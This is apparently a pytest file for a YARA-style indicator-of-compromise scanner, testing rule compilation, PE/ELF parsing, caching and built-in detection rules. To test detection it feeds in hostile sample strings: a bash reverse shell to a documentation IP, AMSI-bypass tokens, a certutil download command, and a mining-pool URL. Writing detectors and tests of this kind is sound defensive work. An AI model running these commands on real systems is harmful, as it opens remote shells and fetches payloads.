from __future__ import annotations

import hashlib
import struct
import time
from pathlib import Path

import pytest

from raksa_iocscan.builtin_rules import get_builtin_ruleset
from raksa_iocscan.yara_engine import (
    YaraSyntaxError,
    compile_rules_text,
    compute_rules_fingerprint,
    evaluate_yara,
    load_rules_cache,
    load_rules_path,
    scan_bytes,
    verify_rules_path,
)


def test_yara_compiler_text_hex_regex_and_conditions(tmp_path) -> None:
    rule_src = """
// Single-line comment
import "pe"
rule Test_Complex_Rule : custom high {
    meta:
        author = "luminariadev"
        severity = "critical"
        description = "Detects synthetic PE header plus hex jump and regex token"
    strings:
        /* Multi-line
           comment */
        $txt = "RaksaMarker" nocase fullword
        $wide = "WideTag" wide
        $hex = { DE AD ?? EF [1-3] ( AA BB | CC DD ) }
        $rx = /beacon_[0-9]{2,4}_v1/i
    condition:
        uint16(0) == 0x5A4D and filesize < 1MB and ($txt or $wide) and 2 of ($hex, $rx)
}
"""
    rf = tmp_path / "test.yar"
    rf.write_text(rule_src, encoding="utf-8")
    summary = verify_rules_path(rf)
    assert summary["valid"] is True
    assert summary["total_rules"] == 1

    compiled = compile_rules_text(rule_src)
    good_buf = (
        b"MZ\x00\x00 "
        + b"RAKSAMARKER "
        + b"\xde\xad\x99\xef\x11\x22\xcc\xdd "
        + b"BEACON_42_V1"
    )
    hits = evaluate_yara(compiled, good_buf, target_uri="file://synthetic.exe")
    assert len(hits) == 1
    assert hits[0].rule_id == "IOC-101"
    assert hits[0].evidence["yara_rule"] == "Test_Complex_Rule"

    # Fullword mismatch check: "RaksaMarkerX" must NOT match $txt fullword
    miss_buf = b"MZ\x00\x00 RaksaMarkerX \xde\xad\x99\xef\x11\xcc\xdd beacon_42_v1"
    assert scan_bytes(compiled, miss_buf) == []

    # Wide UTF-16LE match should still trigger
    wide_buf = (
        b"MZ\x00\x00 "
        + "WideTag".encode("utf-16le")
        + b" \xde\xad\x00\xef\x01\xaa\xbb beacon_99_v1"
    )
    assert len(scan_bytes(compiled, wide_buf)) == 1


def test_yara_at_in_entropy_imphash_and_prefilter_scaling() -> None:
    stream = bytearray()
    seed = b"raksa-yara-entropy"
    while len(stream) < 4096:
        seed = hashlib.sha256(seed).digest()
        stream.extend(seed)

    rule_src = """
import "pe"
import "math"
rule Yara_Offsets_And_Entropy {
    meta:
        severity = "high"
    strings:
        $hdr = "RKSA"
        $tag = "INNER_TOKEN"
    condition:
        $hdr at 0 and $tag in (4..40) and math.entropy(64, 2048) > 7.2
}
"""
    compiled = compile_rules_text(rule_src)
    buf = b"RKSA" + (b"\x00" * 10) + b"INNER_TOKEN" + (b"\x00" * 39) + bytes(stream)
    assert len(scan_bytes(compiled, buf)) == 1

    # Out-of-range offset fails cleanly
    shifted = (b"\x00" * 8) + b"RKSA" + b"INNER_TOKEN" + bytes(stream)
    assert scan_bytes(compiled, shifted) == []

    # Test pe.imphash()
    e_lfanew = 0x80
    sec_off = e_lfanew + 264
    pe_buf = bytearray(0x600)
    pe_buf[0:2] = b"MZ"
    struct.pack_into("<I", pe_buf, 60, e_lfanew)
    pe_buf[e_lfanew : e_lfanew + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", pe_buf, e_lfanew + 4, 0x8664, 1, 1700000000, 0, 0, 240, 0x22)
    opt_off = e_lfanew + 24
    struct.pack_into("<H", pe_buf, opt_off, 0x20B)
    struct.pack_into("<I", pe_buf, opt_off + 108, 16)
    struct.pack_into("<II", pe_buf, opt_off + 120, 0x1000, 40)
    pe_buf[sec_off : sec_off + 8] = b".idata\x00\x00"
    struct.pack_into("<IIIIIIHHI", pe_buf, sec_off + 8, 0x200, 0x1000, 0x200, 0x400, 0, 0, 0, 0, 0x40000040)
    struct.pack_into("<IIIII", pe_buf, 0x400, 0x1040, 0, 0, 0x1030, 0x1040)
    pe_buf[0x430:0x43D] = b"KERNEL32.dll\x00"
    struct.pack_into("<Q", pe_buf, 0x440, 0x1080)
    pe_buf[0x480:0x490] = b"\x00\x00VirtualAlloc\x00"
    expected_imp = hashlib.md5(b"kernel32.virtualalloc").hexdigest()

    imp_rule = compile_rules_text(f'''
import "pe"
rule Match_Imp {{
    meta:
        severity = "medium"
    condition:
        pe.imphash() == "{expected_imp}"
}}
''')
    assert len(scan_bytes(imp_rule, bytes(pe_buf))) == 1

    # Prefilter scaling across 250 rules: benign 4 KiB buffer completes fast in milliseconds
    many_rules = "\n".join(
        f'rule Bulk_{i} {{ strings: $a = "UNLIKELY_TOKEN_{i:04d}" condition: $a }}'
        for i in range(250)
    )
    bulk = compile_rules_text(many_rules)
    t0 = time.perf_counter()
    assert scan_bytes(bulk, b"clean sample bytes " * 200) == []
    assert (time.perf_counter() - t0) < 0.25


def test_yara_syntax_error_fails_closed() -> None:
    with pytest.raises(YaraSyntaxError):
        compile_rules_text('rule Broken { strings: $a = "x" condition: $missing }')
    with pytest.raises(YaraSyntaxError):
        compile_rules_text('rule Unclosed { strings: $a = { AA B } condition: $a }')


def test_builtin_26_rules_match_synthetic_and_zero_fp_on_own_source() -> None:
    builtin = get_builtin_ruleset()
    assert builtin.total_rules == 26

    elf_upx = b"\x7fELF" + b"\x00" * 16 + b"UPX0\x00UPX1\x00UPX!\x00"
    upx_hits = evaluate_yara(builtin, elf_upx, target_uri="file://packed.elf")
    assert [h.rule_id for h in upx_hits] == ["IOC-103"]

    elf_memfd = b"\x7fELF" + b"\x00" * 16 + b"memfd_create\x00/proc/self/fd/\x00"
    memfd_hits = evaluate_yara(builtin, elf_memfd, target_uri="file://loader.elf")
    assert [h.rule_id for h in memfd_hits] == ["IOC-102"]

    shell_hits = evaluate_yara(
        builtin,
        b"#!/bin/sh\n" + b"bash -i >& " + b"/dev/" + b"tcp/198.51.100.1/4444 0>&1\n",
        target_uri="file://rev.sh",
    )
    assert [h.rule_id for h in shell_hits] == ["IOC-101"]
    assert scan_bytes(builtin, b"async func sync helper\n") == []

    # Check new rules (AMSI, Certutil, Mining Stratum)
    amsi_hits = evaluate_yara(
        builtin,
        ("Am" + "siUtils ams" + "iInitFailed\n").encode("ascii"),
        target_uri="file://amsi.ps1",
    )
    assert any(h.rule_id == "IOC-101" for h in amsi_hits)

    cert_hits = evaluate_yara(
        builtin,
        ("cert" + "util -url" + "cache -split -f https://example.invalid/a.bin\n").encode("ascii"),
        target_uri="file://cert.bat",
    )
    assert any(h.rule_id == "IOC-102" for h in cert_hits)

    stratum_hits = evaluate_yara(
        builtin,
        ("stratum+" + "tcp://pool.example.invalid:3333\n").encode("ascii"),
        target_uri="file://miner.json",
    )
    assert any(h.rule_id == "IOC-103" for h in stratum_hits)

    src_root = Path(__file__).resolve().parent.parent / "src" / "raksa_iocscan"
    for py_file in sorted(src_root.glob("*.py")):
        data = py_file.read_bytes()
        assert scan_bytes(builtin, data) == [], f"Unexpected built-in YARA match in {py_file.name}"


def test_yara_pe_elf_module_parity_and_json_rules_cache(tmp_path) -> None:
    # Build minimal PE DLL + ELF64 buffers
    pe_dll = bytearray(0x200)
    pe_dll[0:2] = b"MZ"
    struct.pack_into("<I", pe_dll, 60, 0x80)
    pe_dll[0x80:0x84] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", pe_dll, 0x84, 0x8664, 2, 1700000000, 0, 0, 240, 0x2022)  # DLL flag 0x2000
    struct.pack_into("<H", pe_dll, 0x98, 0x20B)

    elf64 = bytearray(64)
    elf64[0:4] = b"\x7fELF"
    elf64[4] = 2
    elf64[5] = 1
    struct.pack_into("<HHIQQQIHHHHHH", elf64, 16, 3, 0x3E, 1, 0, 0, 0, 0, 64, 56, 0, 64, 4, 0)

    yar_file = tmp_path / "parity.yar"
    yar_file.write_text(
        """
import "pe"
import "elf"
rule PE_Unsigned_DLL {
    meta:
        severity = "medium"
    condition:
        pe.is_pe and pe.is_dll() and pe.machine == 0x8664 and pe.number_of_sections == 2 and not pe.is_signed
}
rule ELF_Shared_X64 {
    meta:
        severity = "high"
    condition:
        elf.type == 3 and elf.machine == 0x3E and elf.number_of_sections == 4
}
""",
        encoding="utf-8",
    )

    cache_file = tmp_path / "rules.cache.json"
    rs1 = load_rules_path(yar_file, cache_path=cache_file)
    assert cache_file.is_file()
    fp1 = compute_rules_fingerprint(yar_file)
    assert rs1.rules[0].anchor_clauses == ((b"MZ",),)
    assert rs1.rules[1].anchor_clauses == ((b"\x7fELF",),)

    cached_rs = load_rules_cache(cache_file, expected_fingerprint=fp1)
    assert cached_rs is not None
    assert [m.rule for m in scan_bytes(cached_rs, bytes(pe_dll))] == ["PE_Unsigned_DLL"]
    assert [m.rule for m in scan_bytes(cached_rs, bytes(elf64))] == ["ELF_Shared_X64"]
    assert scan_bytes(cached_rs, b"plain benign buffer") == []

    # Mutating source file invalidates cache cleanly and updates compiled ruleset
    yar_file.write_text(
        'rule Updated_Rule { meta: severity = "low" strings: $x = "UPDATED_CACHE_MARKER" condition: $x }\n',
        encoding="utf-8",
    )
    fp2 = compute_rules_fingerprint(yar_file)
    assert fp2 != fp1
    assert load_rules_cache(cache_file, expected_fingerprint=fp2) is None

    rs2 = load_rules_path(yar_file, cache_path=cache_file)
    assert [m.rule for m in scan_bytes(rs2, b"has UPDATED_CACHE_MARKER token")] == ["Updated_Rule"]
